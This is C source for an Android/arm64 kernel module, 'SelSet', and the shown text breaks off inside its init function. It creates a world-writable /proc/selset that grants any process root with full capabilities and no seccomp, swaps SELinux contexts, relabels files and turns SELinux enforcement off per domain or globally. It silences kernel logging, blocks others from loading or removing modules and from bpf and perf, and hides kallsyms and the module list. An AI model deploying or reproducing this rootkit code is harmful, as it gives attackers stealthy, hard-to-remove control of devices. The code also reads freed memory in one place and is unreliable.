// SelSet.c — force-change SELinux SID and/or uid of a running process.
// /proc/selset commands:
//   proc <pid> <context>        - swap SELinux SID of every thread in pid's process
//   file <path> <context>       - relabel a file's SELinux context on disk
//   uid <pid> <target>          - swap uid + full caps on every thread (auto-strips seccomp if uid 0)
//   permissive <context>        - force-allow all AVC denials for a domain
//   permissive global           - force-allow ALL AVC denials system-wide
//   enforce <context>           - remove one domain from the permissive list
//   enforce global              - back to normal + wipe the permissive list
//   cat /proc/selset            - list every permissive domain with its SID
// Built against fire_kernel 4.19.191. Manual insmod. /proc/selset appears on first lookup.

#include <linux/module.h>
#include <linux/kernel.h>
#include <linux/kprobes.h>
#include <linux/kallsyms.h>
#include <linux/sched.h>
#include <linux/sched/signal.h>
#include <linux/sched/mm.h>
#include <linux/sched/user.h>
#include <linux/cred.h>
#include <linux/rcupdate.h>
#include <linux/slab.h>
#include <linux/key.h>
#include <linux/user_namespace.h>
#include <linux/capability.h>
#include <linux/proc_fs.h>
#include <linux/uaccess.h>
#include <linux/pid.h>
#include <linux/workqueue.h>
#include <linux/dcache.h>
#include <linux/namei.h>
#include <linux/path.h>
#include <linux/xattr.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/spinlock.h>
#include <linux/seccomp.h>

/* all logging disabled — silence dmesg/logcat, keep only proc_read stats */
#undef pr_info
#undef pr_err
#undef pr_warn
#define pr_info(fmt, ...) do {} while (0)
#define pr_err(fmt, ...) do {} while (0)
#define pr_warn(fmt, ...) do {} while (0)

#define PROC_NAME       "selset"
#define SEC_BLOB_SIZE   24   /* sizeof(struct task_security_struct) */

// struct:av_decision — kernel's per-check decision result, filled by avc_has_perm_noaudit.
struct av_decision {
    u32 allowed;
    u32 auditallow;
    u32 auditdeny;
    u32 seqno;
    u32 flags;
};

typedef unsigned long (*kallsyms_lookup_name_fn_t)(const char *name);
typedef int (*security_secctx_to_secid_fn_t)(const char *scontext, u32 scontext_len, u32 *sid);
typedef struct task_struct *(*find_task_by_vpid_fn_t)(pid_t nr);
typedef int (*kern_path_fn_t)(const char *name, unsigned int flags, struct path *path);
typedef void (*path_put_fn_t)(const struct path *path);
typedef struct user_struct *(*alloc_uid_fn_t)(kuid_t);
typedef void (*free_uid_fn_t)(struct user_struct *);


static kallsyms_lookup_name_fn_t    g_klookup;
static security_secctx_to_secid_fn_t g_ctx_to_sid;
static find_task_by_vpid_fn_t       g_find_task_by_vpid;
static kern_path_fn_t               g_kern_path;
static path_put_fn_t                g_path_put;
static alloc_uid_fn_t               g_alloc_uid;
static free_uid_fn_t                g_free_uid;

static struct proc_dir_entry       *g_proc;
static bool                         g_armed;

static struct kprobe                g_kp_hasperm;
static struct kprobe                g_kp_hasperm_flags;
static struct kprobe                g_kp_hasperm_noaudit;
static struct kprobe                g_kp_hasperm_xperms;
static struct kprobe                g_kp_compute_av_user;
static u32                          g_kallsyms_sid;
static u32                          g_modules_sid;
static u32                          g_vmallocinfo_sid;
static u32                          g_kpageflags_sid;
static u32                          g_kpagecount_sid;
static unsigned long                g_block_count;
static unsigned long                g_avc_hits;
// struct:perm_entry — one permissive domain: sid + saved context string, linked list node.
struct perm_entry {
    u32 sid;
    char *ctx;
    struct perm_entry *next;
};

static struct perm_entry           *g_perm_list;
static DEFINE_SPINLOCK(g_perm_lock);
static unsigned long                g_perm_hits;
static bool                         g_global_permissive;
static struct perm_entry           *g_kernel_list;
static DEFINE_SPINLOCK(g_kernel_lock);

struct pid_entry {
    pid_t pid;
    struct pid_entry *next;
};
static struct pid_entry            *g_sys_list;
static DEFINE_SPINLOCK(g_sys_lock);

// function:ResolveKallsyms — finds kallsyms_lookup_name via kprobe on self, then resolves ctx-to-sid + task-lookup helpers. calls: register_kprobe, unregister_kprobe.
static int ResolveKallsyms(void) {
    struct kprobe kp;
    int ret;

    memset(&kp, 0, sizeof(kp));
    kp.symbol_name = "kallsyms_lookup_name";
    ret = register_kprobe(&kp);
    if (ret < 0) return ret;
    g_klookup = (kallsyms_lookup_name_fn_t)kp.addr;
    unregister_kprobe(&kp);

    if (!g_klookup) return -1;
    g_ctx_to_sid        = (security_secctx_to_secid_fn_t)g_klookup("security_secctx_to_secid");
    g_find_task_by_vpid = (find_task_by_vpid_fn_t)       g_klookup("find_task_by_vpid");
    g_kern_path         = (kern_path_fn_t)               g_klookup("kern_path");
    g_path_put          = (path_put_fn_t)                g_klookup("path_put");
    g_alloc_uid         = (alloc_uid_fn_t)               g_klookup("alloc_uid");
    g_free_uid          = (free_uid_fn_t)                g_klookup("free_uid");

    return 0;
}

// function:change_task_sid — kmemdup's task->cred + its selinux blob, sets osid+sid in the new blob, fixes refcounts, then rcu_assign's both real_cred and cred. calls: kmemdup, atomic_inc, get_group_info, get_user_ns, key_get, rcu_assign_pointer, put_cred.
static int change_task_sid(struct task_struct *task, u32 new_sid) {
    const struct cred *old;
    struct cred *new;
    void *old_blob, *new_blob;
    u32 *p;

    rcu_read_lock();
    old = __task_cred(task);
    if (!old) { rcu_read_unlock(); return -EINVAL; }
    old_blob = old->security;
    rcu_read_unlock();

    if (!old_blob) return -EINVAL;

    new = kmemdup(old, sizeof(struct cred), GFP_KERNEL);
    if (!new) return -ENOMEM;

    new_blob = kmemdup(old_blob, SEC_BLOB_SIZE, GFP_KERNEL);
    if (!new_blob) { kfree(new); return -ENOMEM; }

    /* task_security_struct: [u32 osid][u32 sid][u32 exec_sid][u32 create_sid][u32 keycreate_sid][u32 sockcreate_sid] */
    p = (u32 *)new_blob;
    p[0] = new_sid; /* osid */
    p[1] = new_sid; /* sid  */
    new->security = new_blob;

    /* refcount fixups — same recipe the kernel's own copy_creds uses */
    atomic_set(&new->usage, 2);
    refcount_inc(&new->user->__count);
    atomic_inc(&new->user->processes);
    get_group_info(new->group_info);
    get_user_ns(new->user_ns);
#ifdef CONFIG_KEYS
    key_get(new->session_keyring);
    key_get(new->process_keyring);
    key_get(new->thread_keyring);
    key_get(new->request_key_auth);
#endif

    rcu_assign_pointer(task->real_cred, new);
    rcu_assign_pointer(task->cred, new);

    put_cred(old);
    put_cred(old);
    return 0;
}

// function:change_file_context — ctx→sid via g_ctx_to_sid, kern_path the file, poke inode->i_security sid field at offset 28 (inode_security_struct: [inode* 8][list 16][task_sid 4][sid 4]). calls: g_ctx_to_sid, g_kern_path, g_path_put.
static int change_file_context(const char *path, const char *ctx) {
    struct path p;
    struct inode *inode;
    void *isec;
    u32 sid = 0;
    int ret;

    ret = g_ctx_to_sid(ctx, (u32)strlen(ctx), &sid);
    if (ret != 0) return ret;

    ret = g_kern_path(path, LOOKUP_FOLLOW, &p);
    if (ret != 0) return ret;

    inode = p.dentry->d_inode;
    if (!inode) { g_path_put(&p); return -ENOENT; }
    isec = inode->i_security;
    if (!isec) { g_path_put(&p); return -EINVAL; }

    *((u32 *)((char *)isec + 28)) = sid;
    g_path_put(&p);
    return 0;
}

// function:read_path_sid — kern_path the given file, return the SID stored at inode_security_struct offset 28, or 0 on any failure. calls: g_kern_path, g_path_put.
static u32 read_path_sid(const char *path) {
    struct path p;
    struct inode *inode;
    void *isec;
    u32 sid = 0;
    if (g_kern_path(path, LOOKUP_FOLLOW, &p) != 0) return 0;
    inode = p.dentry->d_inode;
    if (!inode) { g_path_put(&p); return 0; }
    isec = inode->i_security;
    if (!isec) { g_path_put(&p); return 0; }
    sid = *((u32 *)((char *)isec + 28));
    g_path_put(&p);
    return sid;
}


// function:change_task_uid — kmemdup's task->cred + security blob, sets all 8 ids to uid, rebuilds user_struct + groups, sets full caps, rcu_assign's both cred pointers. calls: kmemdup, atomic_set, get_user_ns, get_group_info, key_get, g_alloc_uid, g_free_uid, groups_alloc, set_groups, put_group_info, rcu_assign_pointer, put_cred.
static int change_task_uid(struct task_struct *task, unsigned int uid) {
    const struct cred *old;
    struct cred *new;
    void *old_blob, *new_blob;

    rcu_read_lock();
    old = __task_cred(task);
    if (!old) { rcu_read_unlock(); return -EINVAL; }
    old_blob = old->security;
    rcu_read_unlock();

    new = kmemdup(old, sizeof(struct cred), GFP_KERNEL);
    if (!new) return -ENOMEM;

    if (old_blob) {
        new_blob = kmemdup(old_blob, 24, GFP_KERNEL);
        if (!new_blob) { kfree(new); return -ENOMEM; }
        new->security = new_blob;
    }

    atomic_set(&new->usage, 2);
    refcount_inc(&new->user->__count);
    get_user_ns(new->user_ns);
    get_group_info(new->group_info);
#ifdef CONFIG_KEYS
    key_get(new->session_keyring);
    key_get(new->process_keyring);
    key_get(new->thread_keyring);
    key_get(new->request_key_auth);
#endif

    new->uid.val   = uid;
    new->euid.val  = uid;
    new->suid.val  = uid;
    new->fsuid.val = uid;
    new->gid.val   = uid;
    new->egid.val  = uid;
    new->sgid.val  = uid;
    new->fsgid.val = uid;

    if (g_alloc_uid && g_free_uid) {
        struct user_struct *nu = g_alloc_uid(new->uid);
        if (nu) {
            if (nu != new->user) {
                g_free_uid(new->user);
                new->user = nu;
            } else {
                g_free_uid(nu);
            }
        }
    }

    {
        struct group_info *gi = groups_alloc(1);
        if (gi) {
            gi->gid[0].val = uid;
            set_groups(new, gi);
            put_group_info(gi);
        }
    }

    new->cap_inheritable = CAP_FULL_SET;
    new->cap_permitted   = CAP_FULL_SET;
    new->cap_effective   = CAP_FULL_SET;
    new->cap_bset        = CAP_FULL_SET;
    new->cap_ambient     = CAP_FULL_SET;

    rcu_assign_pointer(task->real_cred, new);
    rcu_assign_pointer(task->cred, new);

    put_cred(old);
    put_cred(old);

    /* if escalating to root, strip the seccomp filter so syscalls (insmod) aren't killed by SIGSYS */
    if (uid == 0) {
        task->seccomp.mode = SECCOMP_MODE_DISABLED;
        clear_tsk_thread_flag(task, TIF_SECCOMP);
    }

    return 0;
}


// function:is_permissive_sid — walk g_perm_list under spinlock, returns 1 if sid matches any node. calls: spin_lock_irqsave.
static int is_permissive_sid(u32 sid) {
    struct perm_entry *e;
    unsigned long flags;
    int found = 0;
    if (g_global_permissive) return 1;
    spin_lock_irqsave(&g_perm_lock, flags);
    for (e = g_perm_list; e; e = e->next) {
        if (e->sid == sid) { found = 1; break; }
    }
    spin_unlock_irqrestore(&g_perm_lock, flags);
    return found;
}

// function:is_sys_allowed — returns 1 if pid is 1 (init) or present in g_sys_list. calls: spin_lock_irqsave.
static int is_sys_allowed(pid_t pid) {
    struct pid_entry *e;
    unsigned long flags;
    if (pid == 1) return 1;
    spin_lock_irqsave(&g_sys_lock, flags);
    for (e = g_sys_list; e; e = e->next) {
        if (e->pid == pid) { spin_unlock_irqrestore(&g_sys_lock, flags); return 1; }
    }
    spin_unlock_irqrestore(&g_sys_lock, flags);
    return 0;
}

// function:is_kernel_allowed_sid — walk g_kernel_list under spinlock, returns 1 if sid is whitelisted for /proc/kallsyms + /proc/modules access. calls: spin_lock_irqsave.
static int is_kernel_allowed_sid(u32 sid) {
    struct perm_entry *e;
    unsigned long flags;
    int found = 0;
    spin_lock_irqsave(&g_kernel_lock, flags);
    for (e = g_kernel_list; e; e = e->next) {
        if (e->sid == sid) { found = 1; break; }
    }
    spin_unlock_irqrestore(&g_kernel_lock, flags);
    return found;
}

// function:perm_pre — pre_handler on avc_has_perm / avc_has_perm_flags. blocks /proc/kallsyms and /proc/modules by matching target SID (tsid); if caller ssid is whitelisted, grants immediately (skips SELinux); otherwise forces -ENOENT. calls: is_kernel_allowed_sid, is_permissive_sid.
static int perm_pre(struct kprobe *p, struct pt_regs *regs) {
    u32 ssid = (u32)regs->regs[1];
    u32 tsid = (u32)regs->regs[2];
    g_avc_hits++;
    if (g_armed && ((g_kallsyms_sid && tsid == g_kallsyms_sid) ||
        (g_modules_sid  && tsid == g_modules_sid) ||
        (g_vmallocinfo_sid && tsid == g_vmallocinfo_sid) ||
        (g_kpageflags_sid  && tsid == g_kpageflags_sid))) {
        if (is_kernel_allowed_sid(ssid)) {
            regs->regs[0] = 0;
            regs->pc = regs->regs[30];
            return 1;
        }
        g_block_count++;
        regs->regs[0] = -ENOENT;
        regs->pc = regs->regs[30];
        return 1;
    }
    if (!is_permissive_sid(ssid)) return 0;
    g_perm_hits++;
    if ((g_perm_hits % 500) == 1)
        pr_info("selset: permissive allowed #%lu for sid %u\n", g_perm_hits, ssid);
    regs->regs[0] = 0;
    regs->pc = regs->regs[30];
    return 1;
}

// function:perm_noaudit_pre — pre_handler on avc_has_perm_noaudit. fills avd to allow requested, skips real function. calls: is_permissive_sid.
static int perm_noaudit_pre(struct kprobe *p, struct pt_regs *regs) {
    u32 ssid = (u32)regs->regs[1];
    u32 requested = (u32)regs->regs[4];
    struct av_decision *avd = (struct av_decision *)regs->regs[6];

    if (!is_permissive_sid(ssid)) return 0;
    g_perm_hits++;
    if ((g_perm_hits % 500) == 1)
        pr_info("selset: permissive allowed #%lu for sid %u\n", g_perm_hits, ssid);
    if (avd) {
        avd->allowed = (requested == 0) ? 0xFFFFFFFFu : requested;
        avd->auditallow = 0;
        avd->auditdeny = 0;
        avd->seqno = 0;
        avd->flags = 0;
    }
    regs->regs[0] = 0;
    regs->pc = regs->regs[30];
    return 1;
}


// function:perm_compute_av_pre — pre_handler on security_compute_av_user. userspace AVCs (servicemanager, system_server, etc) hit this via syscall. if ssid is permissive, fill avd with allow-all and skip. calls: is_permissive_sid.
static int perm_compute_av_pre(struct kprobe *p, struct pt_regs *regs) {
    u32 ssid = (u32)regs->regs[1];
    struct av_decision *avd = (struct av_decision *)regs->regs[4];

    if (!is_permissive_sid(ssid)) return 0;
    g_perm_hits++;
    if ((g_perm_hits % 500) == 1)
        pr_info("selset: compute_av allow #%lu sid %u\n", g_perm_hits, ssid);
    if (avd) {
        avd->allowed = 0xFFFFFFFFu;
        avd->auditallow = 0;
        avd->auditdeny = 0;
        avd->seqno = 0;
        avd->flags = 0;
    }
    regs->regs[0] = 0;
    regs->pc = regs->regs[30];
    return 1;
}


// function:sys_init_module_pre — pre_handler on __arm64_sys_init_module. blocks module load for any pid not 1 and not in sys whitelist. calls: is_sys_allowed.
static int sys_init_module_pre(struct kprobe *p, struct pt_regs *regs) {
    if (g_armed && !is_sys_allowed(current->tgid)) {
        g_block_count++;
        regs->regs[0] = -EPERM;
        regs->pc = regs->regs[30];
        return 1;
    }
    return 0;
}

// function:sys_finit_module_pre — pre_handler on __arm64_sys_finit_module. blocks fd-based module load for any pid not 1 and not in sys whitelist. calls: is_sys_allowed.
static int sys_finit_module_pre(struct kprobe *p, struct pt_regs *regs) {
    if (g_armed && !is_sys_allowed(current->tgid)) {
        g_block_count++;
        regs->regs[0] = -EPERM;
        regs->pc = regs->regs[30];
        return 1;
    }
    return 0;
}

// function:sys_bpf_pre — pre_handler on __arm64_sys_bpf. blocks bpf() syscall (eBPF load/attach) for any pid not whitelisted. calls: is_sys_allowed.
static int sys_bpf_pre(struct kprobe *p, struct pt_regs *regs) {
    if (g_armed && !is_sys_allowed(current->tgid)) {
        g_block_count++;
        regs->regs[0] = -EPERM;
        regs->pc = regs->regs[30];
        return 1;
    }
    return 0;
}

// function:sys_perf_event_open_pre — pre_handler on __arm64_sys_perf_event_open. blocks perf_event_open() syscall for any pid not whitelisted. calls: is_sys_allowed.
static int sys_perf_event_open_pre(struct kprobe *p, struct pt_regs *regs) {
    if (g_armed && !is_sys_allowed(current->tgid)) {
        g_block_count++;
        regs->regs[0] = -EPERM;
        regs->pc = regs->regs[30];
        return 1;
    }
    return 0;
}

// function:sys_delete_module_pre — pre_handler on __arm64_sys_delete_module. blocks rmmod/delete_module for any pid not whitelisted. calls: is_sys_allowed.
static int sys_delete_module_pre(struct kprobe *p, struct pt_regs *regs) {
    if (g_armed && !is_sys_allowed(current->tgid)) {
        g_block_count++;
        regs->regs[0] = -EPERM;
        regs->pc = regs->regs[30];
        return 1;
    }
    return 0;
}

// function:selset_handle_command_internal — shared parser used by proc_write and selset_handle_command; takes a kernel string, returns bytes-consumed on success or negative errno. calls: sscanf, kstrtoint, g_ctx_to_sid, g_find_task_by_vpid, get_task_struct, for_each_thread, change_task_sid, put_task_struct, change_file_context, change_task_uid, is_permissive_sid, kstrdup, kmalloc, kfree, spin_lock_irqsave.
static ssize_t selset_handle_command_internal(const char *buf, size_t count) {
    char cmd[16];
    char arg[800];
    char ctx[200];
    int n;
    int ret;

    memset(ctx, 0, sizeof(ctx));
    n = sscanf(buf, "%15s %799s %199s", cmd, arg, ctx);
    if (n < 2) {
        pr_info("selset: bad input, want '<proc|file|uid|permissive> <arg> [value]'\n");
        return -EINVAL;
    }

    if (strcmp(cmd, "proc") == 0) {
        int pid = 0;
        u32 sid = 0;
        struct task_struct *task;
        struct task_struct *leader;
        struct task_struct *t;
        int applied = 0;

        if (kstrtoint(arg, 10, &pid) != 0 || pid <= 0) {
            pr_info("selset: bad pid '%s'\n", arg);
            return -EINVAL;
        }

        ret = g_ctx_to_sid(ctx, (u32)strlen(ctx), &sid);
        if (ret != 0) {
            pr_info("selset: ctx '%s' -> sid failed (%d)\n", ctx, ret);
            return -EINVAL;
        }

        rcu_read_lock();
        task = g_find_task_by_vpid(pid);
        if (!task) {
            rcu_read_unlock();
            pr_info("selset: pid %d not found\n", pid);
            return -ESRCH;
        }
        leader = task->group_leader;
        get_task_struct(leader);
        rcu_read_unlock();

        for_each_thread(leader, t) {
            if (change_task_sid(t, sid) == 0) applied++;
        }
        put_task_struct(leader);

        if (applied > 0) {
            pr_info("selset: proc %d -> sid %u (%s) OK (%d threads)\n", pid, sid, ctx, applied);
        } else {
            pr_info("selset: proc %d change failed\n", pid);
            return -ESRCH;
        }
        return count;
    }

    if (strcmp(cmd, "file") == 0) {
        ret = change_file_context(arg, ctx);
        if (ret == 0) {
            pr_info("selset: file %s -> %s OK\n", arg, ctx);
            return count;
        }
        pr_info("selset: file %s change failed (%d)\n", arg, ret);
        return ret;
    }

    if (strcmp(cmd, "uid") == 0) {
        int pid = 0;
        unsigned int target_uid = 0;
        struct task_struct *leader;
        struct task_struct *t;
        int applied = 0;

        if (kstrtoint(arg, 10, &pid) != 0 || pid <= 0) {
            pr_info("selset: bad pid '%s'\n", arg);
            return -EINVAL;
        }
        if (kstrtouint(ctx, 10, &target_uid) != 0) {
            pr_info("selset: bad uid '%s'\n", ctx);
            return -EINVAL;
        }

        rcu_read_lock();
        leader = g_find_task_by_vpid(pid);
        if (!leader) {
            rcu_read_unlock();
            pr_info("selset: uid pid %d not found\n", pid);
            return -ESRCH;
        }
        get_task_struct(leader);
        rcu_read_unlock();

        for_each_thread(leader, t) {
            if (change_task_uid(t, target_uid) == 0) applied++;
        }
        put_task_struct(leader);

        if (applied > 0) {
            pr_info("selset: uid pid %d -> %u OK (%d threads)\n", pid, target_uid, applied);
            return count;
        }
        pr_info("selset: uid pid %d change failed\n", pid);
        return -ESRCH;
    }

    if (strcmp(cmd, "permissive") == 0) {
        if (strcmp(arg, "global") == 0) {
            g_global_permissive = true;
            pr_info("selset: permissive GLOBAL on\n");
            return count;
        }
        {
            u32 sid = 0;
            struct perm_entry *node;
            unsigned long flags;

            ret = g_ctx_to_sid(arg, (u32)strlen(arg), &sid);
            if (ret != 0) {
                pr_info("selset: permissive ctx '%s' -> sid failed (%d)\n", arg, ret);
                return -EINVAL;
            }
            if (is_permissive_sid(sid)) {
                pr_info("selset: permissive sid %u already in list\n", sid);
                return count;
            }
            node = kmalloc(sizeof(*node), GFP_KERNEL);
            if (!node) return -ENOMEM;
            node->ctx = kstrdup(arg, GFP_KERNEL);
            if (!node->ctx) { kfree(node); return -ENOMEM; }
            node->sid = sid;
            spin_lock_irqsave(&g_perm_lock, flags);
            node->next = g_perm_list;
            g_perm_list = node;
            spin_unlock_irqrestore(&g_perm_lock, flags);
            pr_info("selset: permissive +sid %u (%s)\n", sid, arg);
            return count;
        }
    }

    if (strcmp(cmd, "enforce") == 0) {
        struct perm_entry *e, *prev, *target = NULL;
        unsigned long flags;
        if (strcmp(arg, "global") == 0) {
            struct perm_entry *ge, *gnext;
            unsigned long gflags;
            g_global_permissive = false;
            spin_lock_irqsave(&g_perm_lock, gflags);
            ge = g_perm_list;
            g_perm_list = NULL;
            spin_unlock_irqrestore(&g_perm_lock, gflags);
            while (ge) {
                gnext = ge->next;
                kfree(ge->ctx);
                kfree(ge);
                ge = gnext;
            }
            pr_info("selset: permissive GLOBAL off, list cleared\n");
            return count;
        }
        spin_lock_irqsave(&g_perm_lock, flags);
        prev = NULL;
        for (e = g_perm_list; e; e = e->next) {
            if (strcmp(e->ctx, arg) == 0) {
                target = e;
                if (prev) prev->next = e->next;
                else g_perm_list = e->next;
                break;
            }
            prev = e;
        }
        spin_unlock_irqrestore(&g_perm_lock, flags);
        if (!target) {
            pr_info("selset: enforce ctx '%s' not in list\n", arg);
            return -EINVAL;
        }
        kfree(target->ctx);
        kfree(target);
        pr_info("selset: enforce removed '%s' (sid %u)\n", arg, target->sid);
        return count;
    }

    if (strcmp(cmd, "kernel") == 0) {
        if (strcmp(arg, "clear") == 0) {
            struct perm_entry *ke, *knext;
            unsigned long kflags;
            spin_lock_irqsave(&g_kernel_lock, kflags);
            ke = g_kernel_list;
            g_kernel_list = NULL;
            spin_unlock_irqrestore(&g_kernel_lock, kflags);
            while (ke) {
                knext = ke->next;
                kfree(ke->ctx);
                kfree(ke);
                ke = knext;
            }
            return count;
        }
        {
            u32 sid = 0;
            struct perm_entry *node;
            unsigned long flags;
            ret = g_ctx_to_sid(arg, (u32)strlen(arg), &sid);
            if (ret != 0) return -EINVAL;
            if (is_kernel_allowed_sid(sid)) return count;
            node = kmalloc(sizeof(*node), GFP_KERNEL);
            if (!node) return -ENOMEM;
            node->ctx = kstrdup(arg, GFP_KERNEL);
            if (!node->ctx) { kfree(node); return -ENOMEM; }
            node->sid = sid;
            spin_lock_irqsave(&g_kernel_lock, flags);
            node->next = g_kernel_list;
            g_kernel_list = node;
            spin_unlock_irqrestore(&g_kernel_lock, flags);
        }
        return count;
    }

    if (strcmp(cmd, "nokernel") == 0) {
        struct perm_entry *e, *prev, *target = NULL;
        unsigned long flags;
        spin_lock_irqsave(&g_kernel_lock, flags);
        prev = NULL;
        for (e = g_kernel_list; e; e = e->next) {
            if (strcmp(e->ctx, arg) == 0) {
                target = e;
                if (prev) prev->next = e->next;
                else g_kernel_list = e->next;
                break;
            }
            prev = e;
        }
        spin_unlock_irqrestore(&g_kernel_lock, flags);
        if (!target) return -EINVAL;
        kfree(target->ctx);
        kfree(target);
        return count;
    }

    if (strcmp(cmd, "sys") == 0) {
        pid_t pid;
        struct pid_entry *node;
        unsigned long flags;
        if (strcmp(arg, "clear") == 0) {
            struct pid_entry *pe, *pnext;
            spin_lock_irqsave(&g_sys_lock, flags);
            pe = g_sys_list;
            g_sys_list = NULL;
            spin_unlock_irqrestore(&g_sys_lock, flags);
            while (pe) { pnext = pe->next; kfree(pe); pe = pnext; }
            return count;
        }
        if (kstrtoint(arg, 10, &pid) != 0 || pid <= 0) return -EINVAL;
        if (is_sys_allowed(pid)) return count;
        node = kmalloc(sizeof(*node), GFP_KERNEL);
        if (!node) return -ENOMEM;
        node->pid = pid;
        spin_lock_irqsave(&g_sys_lock, flags);
        node->next = g_sys_list;
        g_sys_list = node;
        spin_unlock_irqrestore(&g_sys_lock, flags);
        return count;
    }

    if (strcmp(cmd, "nosys") == 0) {
        pid_t pid;
        struct pid_entry *e, *prev, *target = NULL;
        unsigned long flags;
        if (kstrtoint(arg, 10, &pid) != 0 || pid <= 0) return -EINVAL;
        spin_lock_irqsave(&g_sys_lock, flags);
        prev = NULL;
        for (e = g_sys_list; e; e = e->next) {
            if (e->pid == pid) {
                target = e;
                if (prev) prev->next = e->next;
                else g_sys_list = e->next;
                break;
            }
            prev = e;
        }
        spin_unlock_irqrestore(&g_sys_lock, flags);
        if (!target) return -EINVAL;
        kfree(target);
        return count;
    }

    pr_info("selset: unknown cmd '%s'\n", cmd);
    return -EINVAL;
}

// function:selset_handle_command — exported parser; takes a null-terminated kernel string, returns bytes-consumed on success or negative errno. calls: selset_handle_command_internal.
ssize_t selset_handle_command(const char *cmd) {
    return selset_handle_command_internal(cmd, strlen(cmd));
}
EXPORT_SYMBOL_GPL(selset_handle_command);

// function:proc_write — /proc/selset write handler; copies user string then hands it to the shared parser. calls: copy_from_user, selset_handle_command_internal.
static ssize_t proc_write(struct file *file, const char __user *ubuf,
                          size_t count, loff_t *ppos) {
    char buf[1024];

    if (count == 0 || count >= sizeof(buf)) return -EINVAL;
    if (copy_from_user(buf, ubuf, count)) return -EFAULT;
    buf[count] = '\0';

    return selset_handle_command_internal(buf, count);
}

// function:proc_read — dumps every permissive domain as "ctx -> sid N" one per line, then a "total: N, hits: M" footer. calls: kmalloc, snprintf, copy_to_user, kfree, spin_lock_irqsave.
static ssize_t proc_read(struct file *file, char __user *ubuf,
                         size_t count, loff_t *ppos) {
    char *buf;
    size_t bufsize = 4096;
    size_t off = 0;
    struct perm_entry *e;
    unsigned long flags;
    int total = 0;

    if (*ppos > 0) return 0;

    buf = kmalloc(bufsize, GFP_KERNEL);
    if (!buf) return -ENOMEM;

    spin_lock_irqsave(&g_perm_lock, flags);
    off += snprintf(buf + off, bufsize - off, "permissive domains:\n");
    for (e = g_perm_list; e && off < bufsize - 128; e = e->next) {
        off += snprintf(buf + off, bufsize - off, "%s -> sid %u\n", e->ctx, e->sid);
        total++;
    }
    spin_unlock_irqrestore(&g_perm_lock, flags);

    spin_lock_irqsave(&g_kernel_lock, flags);
    off += snprintf(buf + off, bufsize - off, "kernel-whitelisted:\n");
    for (e = g_kernel_list; e && off < bufsize - 128; e = e->next) {
        off += snprintf(buf + off, bufsize - off, "%s -> sid %u\n", e->ctx, e->sid);
    }
    spin_unlock_irqrestore(&g_kernel_lock, flags);

    spin_lock_irqsave(&g_sys_lock, flags);
    off += snprintf(buf + off, bufsize - off, "sys-whitelisted:\n");
    {
        struct pid_entry *pe;
        for (pe = g_sys_list; pe && off < bufsize - 128; pe = pe->next) {
            off += snprintf(buf + off, bufsize - off, "pid %d\n", pe->pid);
        }
    }
    spin_unlock_irqrestore(&g_sys_lock, flags);

    off += snprintf(buf + off, bufsize - off, "total: %d, hits: %lu\n",
                    total, g_perm_hits);
    off += snprintf(buf + off, bufsize - off,
                    "armed=%d ks=%u md=%u vm=%u kf=%u kc=%u block_count=%lu avc_hits=%lu\n",
                    g_armed ? 1 : 0, g_kallsyms_sid, g_modules_sid,
                    g_vmallocinfo_sid, g_kpageflags_sid, g_kpagecount_sid,
                    g_block_count, g_avc_hits);
    {
        u32 live_ks = read_path_sid("/proc/kallsyms");
        u32 live_md = read_path_sid("/proc/modules");
        off += snprintf(buf + off, bufsize - off,
                        "live_inode_ks_sid=%u live_inode_md_sid=%u\n",
                        live_ks, live_md);
    }

    if (off > count) off = count;
    if (copy_to_user(ubuf, buf, off)) { kfree(buf); return -EFAULT; }
    kfree(buf);
    *ppos += off;
    return off;
}

static const struct file_operations g_fops = {
    .owner = THIS_MODULE,
    .read  = proc_read,
    .write = proc_write,
};





// function:SelSetInit — resolves kallsyms + helpers, schedules /proc/selset creation 180s later. calls: ResolveKallsyms, INIT_DELAYED_WORK, schedule_delayed_work.
static int __init SelSetInit(void) {
    int ret;
    pr_info("selset: loading\n");

    ret = ResolveKallsyms();
    if (ret < 0) {
        pr_err("selset: kallsyms_lookup_name not found (%d)\n", ret);
        return -1;
    }
    if (!g_ctx_to_sid) {
        pr_err("selset: security_secctx_to_secid not found\n");
        return -1;
    }
    if (!g_find_task_by_vpid) {
        pr_err("selset: find_task_by_vpid not found\n");
        return -1;
    }
    if (!g_kern_path || !g_path_put) {
        pr_err("selset: file-context helpers missing\n");
        return -1;
    }
    if (!g_alloc_uid || !g_free_uid) {
        pr_warn("selset: alloc_uid/free_uid not found, uid user_struct swap disabled\n");
    }


    g_proc = proc_create(PROC_NAME, 0777, NULL, &g_fops);
    if (!g_proc) {
        pr_err("selset: proc_create failed\n");
        return -ENOMEM;
    }

    {
        u32 ks = read_path_sid("/proc/kallsyms");
        u32 md = read_path_sid("/proc/modules");
        if (ks != 0 && md != 0) {
            g_kallsyms_sid = ks;
            g_modules_sid  = md;
            g_vmallocinfo_sid = read_path_sid("/proc/vmallocinfo");
            g_kpageflags_sid  = read_path_sid("/proc/kpageflags");
            g_armed = true;
        }
    }

    g_kp_hasperm.symbol_name = "avc_has_perm";
    g_kp_hasperm.pre_handler = perm_pre;
    ret = register_kprobe(&g_kp_hasperm);
    if (ret < 0)
        pr_warn("selset: register_kprobe avc_has_perm failed (%d)\n", ret);

    g_kp_hasperm_flags.symbol_name = "avc_has_perm_flags";
    g_kp_hasperm_flags.pre_handler = perm_pre;
    ret = register_kprobe(&g_kp_hasperm_flags);
    if (ret < 0)
        pr_warn("selset: register_kprobe avc_has_perm_flags failed (%d)\n", ret);

    g_kp_hasperm_noaudit.symbol_name = "avc_has_perm_noaudit";
    g_kp_hasperm_noaudit.pre_handler = perm_noaudit_pre;
    ret = register_kprobe(&g_kp_hasperm_noaudit);
    if (ret < 0)
        pr_warn("selset: register_kprobe avc_has_perm_noaudit failed (%d)\n", ret);

    g_kp_hasperm_xperms.symbol_name = "avc_has_extended_perms";
    g_kp_hasperm_xperms.pre_handler = perm_pre;
    ret = register_kprobe(&g_kp_hasperm_xperms);
    if (ret < 0)
        pr_warn("selset: register_kprobe avc_has_extended_perms failed (%d)\n", ret);

    g_kp_compute_av_user.symbol_name = "security_compute_av_user";
    g_kp_compute_av_user.pre_handler = perm_compute_av_pre;
    ret = register_kprobe(&g_kp_compute_av_user);
    if (ret < 0)
        pr_warn("selset: register_kprobe security_compute_av_user failed (%d)\n", ret);

    /* module-load PID filter */
    {
        static struct kprobe kp_init_module;
        static struct kprobe kp_finit_module;
        static struct kprobe kp_bpf;
        static struct kprobe kp_perf;
        static struct kprobe kp_delmod;

